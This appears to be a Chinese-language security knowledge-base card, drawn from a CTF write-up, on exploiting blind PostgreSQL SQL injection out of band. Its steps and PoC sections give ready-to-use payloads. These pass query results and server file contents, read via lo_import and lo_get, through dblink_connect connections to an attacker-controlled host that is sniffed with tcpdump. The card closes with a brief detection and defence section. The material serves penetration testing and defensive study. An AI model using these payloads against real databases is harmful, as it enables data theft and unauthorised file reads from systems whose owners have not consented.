---
id: web-generic-sqli-postgres-dblink-connect-oob-user-param-exfil
title: PostgreSQL 盲注 OOB 外带：dblink_connect 把查询结果拼进连接串 user= 参数，攻击者自建 psql 5432 端口 tcpdump 读到明文；pg_read_file 不可用时用 lo_import+lo_get 读文件
type: scenario
domain: web
path: web/generic/sqli
technique: postgres-dblink-connect-out-of-band-user-param-exfil
tags:
- sqli
- postgresql
- oob
- dblink
- blind
- lo-import
- file-read
- ctf
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-15'
updated: '2026-12-15'
verification:
  verified_by: verifier-V1308
  verified_at: '2026-12-15T21:02:48+08:00'
  notes: 已对照原文与图17-24核对：employee_search→user_search 参数名切换注入、dblink_connect 把子查询结果拼进 user= 连接串、自建 PostgreSQL listen_addresses='*' + tcpdump 5432 抓明文、lo_import 返回 oid 24671、pg_largeobject_metadata 枚举 oid、lo_get(16444) 外带 flag；未复跑。
url: /docs/web/generic/sqli/web-generic-sqli-postgres-dblink-connect-oob-user-param-exfil/
draft: false
kb_aliases:
- PostgreSQL 带外注入
- dblink_connect 外带
- 盲注 OOB postgres
- user= 参数回显
- lo_import 盲读文件
- pg_largeobject_metadata oid 枚举
- tcpdump 5432
---

## 一句话结论

一个 PostgreSQL 后台搜索框存在注入（把参数名 `employee_search` 改成 `user_search` 等），但页面只有有/无 warning 的布尔差异且后端异步执行、`pg_sleep` 无时延，常规布尔/时间盲注都难用。改用带外：`dblink_connect` 可用时，构造 `UNION SELECT 1,(SELECT dblink_connect('host=ATTACKER user=' || (查询结果) || ' password=x dbname=postgres')) --`，把待外带数据拼进连接串的 `user=` 部分；攻击者自建 PostgreSQL（`listen_addresses='*'`）并 `tcpdump -nX port 5432`，从连接启动包/认证失败信息里直接读到数据（图中 tcpdump 红框明文 `user.public:information_schema:pg_catalog...`）。`pg_read_file` 被禁时用 `lo_import('/var/lib/postgresql/data/secret')` 把文件读进大对象，遍历 `pg_largeobject_metadata` 的 oid 后 `convert_from(lo_get(oid),'UTF8')` 外带读出 flag。

## 原理

- **注入点**：页面两个搜索框（employees / users），请求参数名随框变化（`?employee_search=`），把 `employee` 段改成 `user` 后 `admin'` 触发 warning/`admin'--` 消失，确认 `users` 表查询可注入。回显最小化 + 异步执行（串行观察无时间差）→ 盲注。
- **dblink_connect 为什么能外带**：`dblink_connect('host=... user=... password=... dbname=...')` 让 PostgreSQL 主动向攻击者指定的主机 5432 建立 PostgreSQL 连接；连接启动阶段客户端会先发送 `user`、`database` 名字，这些字段可以来自子查询：
  `(SELECT dblink_connect('host=ATTACKER user=' || (SELECT string_agg(schema_name,':') FROM information_schema.schemata) || ' password=x dbname=postgres'))`。
  因此把任意查询结果拼进 user=，攻击者监听端就收到明文（原文 tcpdump `-nX -i eth0 port 5432`）。原文提示 user/password 要故意填错（如 password=x），使服务端在认证失败时把带数据的用户名/错误信息回抛（`password authentication failed for user "...oids..."`），tcpdump 里能看到连接参数。
- **为什么不走 DNS**：`dblink` 可用、自搭 psql 更可控（DNSlog 是另一路径）；原文直接装 PostgreSQL `listen_addresses='*'` + tcpdump。
- **文件读取链**：`pg_read_file` 不可用 → `lo_import('/var/lib/postgresql/data/secret')` 以 postgres 身份把文件读入大对象并返回 oid；`pg_largeobject_metadata` 里列出所有 oid（`string_agg(cast(l.oid as text),':')`）；对每个 oid `convert_from(lo_get(<oid>),'UTF8')` 拼进 user= 外带，最终在某个 oid（原文 16444）读到 flag 内容。页面 File manager 的报错 `File /var/lib/postgresql/data/secret cannot be displayed because the current user (Hacker) does not have...` 也泄露了 secret 文件路径/当前用户。
- **为什么成立**：即便响应不回显、不能用时间盲注，SQL 执行层仍允许有副作用的函数（外连/大对象），把数据编码进外连协议字段即可构成带外通道；`lo_import/lo_get` 又把“只读 SELECT 注入”升级为以数据库用户权限读文件。

## 触发条件

- 存在 PostgreSQL 注入（UNION SELECT 或子查询可执行），但响应不回显查询结果、时间盲注无效/异步。
- 数据库用户对 `dblink_connect` 有权限（或为 superuser/已授予），且数据库服务器能出网到攻击者的 5432（防火墙放行出站）。
- 攻击者可自建 PostgreSQL 监听 5432 并 tcpdump，或用 DNSlog 等其他带外通道。
- 文件读取场景：`lo_import`/`lo_get` 可用（默认超级用户或已授权），目标文件对 postgres 系统用户可读；`pg_read_file` 被禁用也可走大对象。
- 已知路径（如报错页泄露的 `/var/lib/postgresql/data/secret`）。

## 利用步骤

1. 找注入：页面两个搜索框参数名不同（employee_search/user_search），交换后 `admin'` 有 warning、`admin'--` 无；确认 Postgres（报错）与异步（升 pg_sleep 无时延）。
2. 自建 PostgreSQL：`postgresql.conf` 设 `listen_addresses='*'`（口令故意填错），公网可达；`tcpdump -nX -i eth0 port 5432`。
3. 连接测试：`a' UNION SELECT 1,(SELECT dblink_connect('host=ATTACKER user=postgres password= dbname=postgres')) --`；tcpdump 见 `user.postgres.database.postgres`。
4. 外带 schema：`... user=' || (SELECT string_agg(schema_name,':') FROM information_schema.schemata) || ' ...` → tcpdump 读 `public:information_schema:pg_catalog`。
5. 外带表名：`string_agg(tablename,':') FROM pg_catalog.pg_tables WHERE schemaname=current_schema()`；`COUNT(*) FROM searches` 为空表。
6. 读文件：`dblink_connect('host=ATTACKER user=' || (SELECT lo_import('/var/lib/postgresql/data/secret')) || ' ...')` 得到 oid；用 `string_agg(cast(l.oid as text),':') FROM pg_largeobject_metadata l` 列 oid；最后 `convert_from(lo_get(16444),'UTF8')` 外带得 flag（认证失败错误里回显 `user.fb{...}.database.postgres`）。

## PoC

```sql
-- 连接 / 外带模板（放进 UNION SELECT 的第二个列位）
a' UNION SELECT 1,(SELECT dblink_connect(
  'host=ATTACKER user=' || (SELECT string_agg(schema_name,':') FROM information_schema.schemata)
  || ' password=x dbname=postgres')) --
```

```text
# 关键步骤 payload（原文）
user=postgres                                   → 确认 dblink_connect 可用
user=string_agg(schema_name,':') FROM information_schema.schemata        → public:information_schema:pg_catalog
user=string_agg(tablename,':') FROM pg_catalog.pg_tables WHERE schemaname=current_schema()
user=COUNT(*) FROM searches                     → 空（无内容）
user=(SELECT lo_import('/var/lib/postgresql/data/secret'))               → 返回 oid（如 24671/16444）
user=string_agg(cast(l.oid as text),':') FROM pg_largeobject_metadata l → oid 列表
user=convert_from(lo_get(16444),'UTF8')        → flag 内容
```

```bash
# 攻击机监听
echo "listen_addresses = '*'" >> postgresql.conf   # 密码/用户故意填错以触发错误回显
tcpdump -nX -i eth0 port 5432
```

## 变体与关联

- 大对象文件读写的通用原理见 [[web-generic-sqli-postgresql-lo-import-file-read-write]]（有回显 UNION 下 lo_import/lo_get/lo_export）；本卡是无回显+异步场景下用 `dblink_connect` 的 user= 把人/文件内容带外，并用 lo_import→pg_largeobject_metadata→lo_get 做盲读文件，触发/通道不同。
- SQL 注入 DNS OOB 见 [[web-generic-sqli-dnslog-oob-exfiltration]]（MySQL/MSSQL/Oracle 的 DNS 通道）；本卡是 PostgreSQL 直连攻击者 psql 的协议字段通道（明文 tcpdump 较 DNS 日志更直接，需出站 5432）。
- 其它 PostgreSQL 利用见 `web-generic-sqli-postgres*` 系列（COPY TO PROGRAM、pg_authid 读写、shared_preload_libraries 等）。
- 变体：dblink_connect 无权限可试 dblink_connect_u/dblink；出站受限可用 DNS 或报错外带；无 lo_import 权限可用 `pg_read_file`/复制表到本地文件（COPY (SELECT..) TO PROGRAM 需 superuser）。

## 检测与防御

- 修复注入：参数化查询（bind_param/prepared statement），不要拼接 search 参数；最小权限数据库账号，撤销 PUBLIC/非超户对 dblink、lo_import、lo_export、pg_read_file 的 EXECUTE 权限。
- 数据库出站限制：禁止数据库服务器对公网 5432 等出站，仅白名单必要依赖；`pg_hba.conf` 收紧。
- 检测：SQL 日志里出现 dblink_connect、lo_import、large object 函数调用、information_schema 聚合；数据库发起异常出站连接；认证失败日志出现带冒号分隔数据的用户名。
- 巡检：`pg_largeobject` 异常增长/lo_import 调用；数据库账号权限审计（dblink 等超级能力）。
